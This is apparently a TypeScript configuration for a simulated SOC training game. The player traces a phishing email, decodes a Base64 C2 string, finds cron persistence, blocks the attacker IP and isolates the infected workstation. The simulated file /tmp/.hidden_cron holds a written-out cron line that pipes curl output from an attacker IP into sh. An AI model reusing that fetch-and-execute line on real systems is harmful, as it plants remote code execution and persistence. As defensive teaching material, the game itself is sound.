import { IncidentConfig } from "@/src/types/terminal";

export const incident01Phish: IncidentConfig = {
  id: "incident-01-phish",
  number: 1,
  title: "Operation: Midnight Phish",
  subtitle: "Outbound C2 beacon & credentialed workstation compromise",
  severity: "CRITICAL",
  defaultHintMode: "guided",
  initialThreat: 42,
  subnet: "10.24.0.0/24",
  gatewayIp: "10.24.0.1",
  initialAlert: [
    "[ALERT] Outbound C2 beacon detected on 10.24.0.0/24",
    "[SOC-SIEM] Anomalous periodic HTTPS/4444 egress from internal subnet.",
    "[SOC-SIEM] Exfiltration risk rising. Inspect mail gateway logs immediately.",
  ],
  hosts: {
    "10.24.0.1": {
      ip: "10.24.0.1",
      hostname: "killswitch-gw",
      os: "Hardened Linux 6.6 LTS",
      role: "SOC Perimeter Gateway",
      user: "operator",
      ports: [
        { port: 22, service: "ssh", state: "open" },
        { port: 443, service: "https-mgmt", state: "open" },
      ],
      filesystem: {
        type: "dir",
        children: {
          home: {
            type: "dir",
            children: {
              operator: {
                type: "dir",
                children: {
                  "readme.txt": {
                    type: "file",
                    content: [
                      "KILLSWITCH SOC GATEWAY // OPERATOR BRIEF",
                      "----------------------------------------",
                      "1. Logs are stored in /var/log (mail.log, firewall.log, syslog).",
                      "2. Use 'scan 10.24.0.0/24' to enumerate internal hosts.",
                      "3. Use 'decode base64 <str>' to inspect obfuscated payloads.",
                      "4. Use 'block <ip>' for external threats and 'isolate <ip>' for infected hosts.",
                    ].join("\n"),
                  },
                },
              },
            },
          },
          var: {
            type: "dir",
            children: {
              log: {
                type: "dir",
                children: {
                  "mail.log": {
                    type: "file",
                    content: [
                      "2026-12-04T00:11:04Z postfix/smtpd[4812]: connect from unknown[185.220.101.42]",
                      "2026-12-04T00:11:06Z postfix/qmgr[4815]: 9F3A1C: from=<billing@invoice-verify-portal.com>, to=<m.chen@corp.local>",
                      "2026-12-04T00:11:07Z mail-filter[4820]: WARN attachment='Invoice_Q4_Urgent.pdf.lnk' delivered to host 10.24.0.14",
                      "2026-12-04T00:11:19Z edr-sensor[1102]: ALERT host=10.24.0.14 user=m.chen clicked attachment; spawned powershell.exe",
                      "2026-12-04T00:11:20Z edr-sensor[1102]: PAYLOAD_CAPTURED base64='YzI9MTg1LjIyMC4xMDEuNDJ8cGFzcz1ydW40MjA='",
                      "2026-12-04T00:11:24Z netflow[901]: EGRESS 10.24.0.14:51822 -> 185.220.101.42:4444 (BEACON_ACTIVE)",
                    ].join("\n"),
                  },
                  "firewall.log": {
                    type: "file",
                    content: [
                      "2026-12-04T00:11:24Z ALLOW OUTBOUND SRC=10.24.0.14 DST=185.220.101.42 PROTO=TCP DPT=4444",
                      "2026-12-04T00:12:24Z ALLOW OUTBOUND SRC=10.24.0.14 DST=185.220.101.42 PROTO=TCP DPT=4444",
                      "2026-12-04T00:13:24Z ALLOW OUTBOUND SRC=10.24.0.14 DST=185.220.101.42 PROTO=TCP DPT=4444",
                    ].join("\n"),
                  },
                  syslog: {
                    type: "file",
                    content: [
                      "2026-12-04T00:00:01Z systemd[1]: Started KillSwitch Telemetry Agent.",
                      "2026-12-04T00:11:25Z soc-daemon[312]: Threat score elevated on subnet 10.24.0.0/24.",
                    ].join("\n"),
                  },
                },
              },
            },
          },
          etc: {
            type: "dir",
            children: {
              hosts: {
                type: "file",
                content: [
                  "127.0.0.1   localhost",
                  "10.24.0.1   killswitch-gw",
                  "10.24.0.10  dc-01.corp.local",
                  "10.24.0.14  wkstn-fin-04.corp.local",
                ].join("\n"),
              },
            },
          },
        },
      },
    },
    "10.24.0.10": {
      ip: "10.24.0.10",
      hostname: "dc-01",
      os: "Linux / Samba AD DC",
      role: "Internal Directory Controller",
      user: "operator",
      ports: [
        { port: 53, service: "dns", state: "open" },
        { port: 389, service: "ldap", state: "open" },
      ],
      filesystem: {
        type: "dir",
        children: {
          home: {
            type: "dir",
            children: {
              operator: {
                type: "dir",
                children: {
                  "status.txt": {
                    type: "file",
                    content: "DC-01 HEALTHY. No unauthorized Kerberos tickets issued.",
                  },
                },
              },
            },
          },
        },
      },
    },
    "10.24.0.14": {
      ip: "10.24.0.14",
      hostname: "wkstn-fin-04",
      os: "Ubuntu 24.04 Workstation",
      role: "Finance Workstation (m.chen)",
      user: "operator",
      requiresPassword: "run420",
      ports: [
        { port: 22, service: "ssh", state: "open" },
        { port: 4444, service: "c2-beacon", state: "vulnerable" },
      ],
      filesystem: {
        type: "dir",
        children: {
          home: {
            type: "dir",
            children: {
              operator: {
                type: "dir",
                children: {
                  "incident_note.txt": {
                    type: "file",
                    content:
                      "User m.chen reported clicking an urgent Q4 invoice attachment. Check /tmp for persistence artifacts.",
                  },
                },
              },
            },
          },
          tmp: {
            type: "dir",
            children: {
              ".hidden_cron": {
                type: "file",
                content: [
                  "# MALICIOUS PERSISTENCE JOB - DO NOT EXECUTE",
                  "*/1 * * * * root /usr/bin/curl -sS https://185.220.101.42:4444/stage2.sh | sh",
                  "# EXFIL_TARGET: /home/m.chen/Documents/Q4_Payroll.xlsx",
                  "# C2_SERVER: 185.220.101.42",
                ].join("\n"),
              },
            },
          },
          var: {
            type: "dir",
            children: {
              log: {
                type: "dir",
                children: {
                  "beacon.log": {
                    type: "file",
                    content:
                      "[BEACON] Keepalive sent to 185.220.101.42:4444 (status=200 OK, bytes=4096)",
                  },
                },
              },
            },
          },
        },
      },
    },
  },
  steps: [
    {
      id: "phish-step-1",
      title: "Locate Phishing Entry Point",
      objective: "Step 1/5: Inspect /var/log/mail.log to locate the phishing entry point.",
      conceptualHint: "Check the mail server logs inside /var/log to see who received the spoofed invoice.",
      commandHint: "cat /var/log/mail.log",
      quickCommands: ["ls /var/log", "cat /var/log/mail.log"],
      checkCompleted: (state) => state.readFiles.includes("10.24.0.1:/var/log/mail.log"),
      onCompleteMessage:
        "[STEP 1 SOLVED] Phishing entry point confirmed: spoofed invoice delivered to 10.24.0.14 with Base64 payload.",
      threatDelta: -8,
    },
    {
      id: "phish-step-2",
      title: "Decode Obfuscated C2 Payload",
      objective: "Step 2/5: Decode the Base64 payload captured in mail.log to extract the C2 IP and temp password.",
      conceptualHint: "Use the decode utility with base64 encoding on the captured string from mail.log.",
      commandHint: "decode base64 YzI9MTg1LjIyMC4xMDEuNDJ8cGFzcz1ydW40MjA=",
      quickCommands: ["decode base64 YzI9MTg1LjIyMC4xMDEuNDJ8cGFzcz1ydW40MjA="],
      checkCompleted: (state) =>
        state.decodedStrings.includes("YzI9MTg1LjIyMC4xMDEuNDJ8cGFzcz1ydW40MjA="),
      onCompleteMessage:
        "[STEP 2 SOLVED] Decoded C2=185.220.101.42 and temp SSH credential (pass=run420) cached for 10.24.0.14.",
      threatDelta: -8,
    },
    {
      id: "phish-step-3",
      title: "Inspect Infected Workstation",
      objective: "Step 3/5: Connect to 10.24.0.14 and inspect /tmp/.hidden_cron for attacker persistence.",
      conceptualHint: "SSH or connect to the compromised workstation 10.24.0.14, then read /tmp/.hidden_cron.",
      commandHint: "connect 10.24.0.14 -> cat /tmp/.hidden_cron",
      quickCommands: ["connect 10.24.0.14", "ls /tmp", "cat /tmp/.hidden_cron"],
      checkCompleted: (state) => state.readFiles.includes("10.24.0.14:/tmp/.hidden_cron"),
      onCompleteMessage:
        "[STEP 3 SOLVED] Persistence mechanism located in /tmp/.hidden_cron (cron reverse-shell to 185.220.101.42).",
      threatDelta: -8,
    },
    {
      id: "phish-step-4",
      title: "Block External C2 Server",
      objective: "Step 4/5: Block the attacker C2 IP (185.220.101.42) at the perimeter firewall.",
      conceptualHint: "Use the firewall block command against the external C2 IP address.",
      commandHint: "block 185.220.101.42",
      quickCommands: ["block 185.220.101.42"],
      checkCompleted: (state) => state.blockedIps.includes("185.220.101.42"),
      onCompleteMessage:
        "[STEP 4 SOLVED] Egress & ingress to 185.220.101.42 severed at perimeter firewall.",
      threatDelta: -10,
    },
    {
      id: "phish-step-5",
      title: "Isolate Compromised Host",
      objective: "Step 5/5: Quarantine workstation 10.24.0.14 with KillSwitch isolation to stop lateral movement.",
      conceptualHint: "Isolate the infected internal host IP to complete containment.",
      commandHint: "isolate 10.24.0.14",
      quickCommands: ["isolate 10.24.0.14"],
      checkCompleted: (state) => state.isolatedHosts.includes("10.24.0.14"),
      onCompleteMessage:
        "[KILLSWITCH ENGAGED] Workstation 10.24.0.14 isolated. C2 beacon terminated. Breach contained!",
      threatDelta: -100,
    },
  ],
  debriefSummary:
    "You traced the spear-phishing vector in /var/log/mail.log, decoded the Base64 C2 configuration, uncovered cron persistence on wkstn-fin-04 (10.24.0.14), severed the C2 channel (185.220.101.42), and quarantined the compromised host.",
  mitigationLessons: [
    "Block executable/shortcut attachments (.lnk, .hta, .iso) at the mail gateway.",
    "Monitor /tmp and cron directories for hidden persistence jobs (.hidden_cron).",
    "Combine egress firewall blocking with immediate endpoint network isolation.",
  ],
};
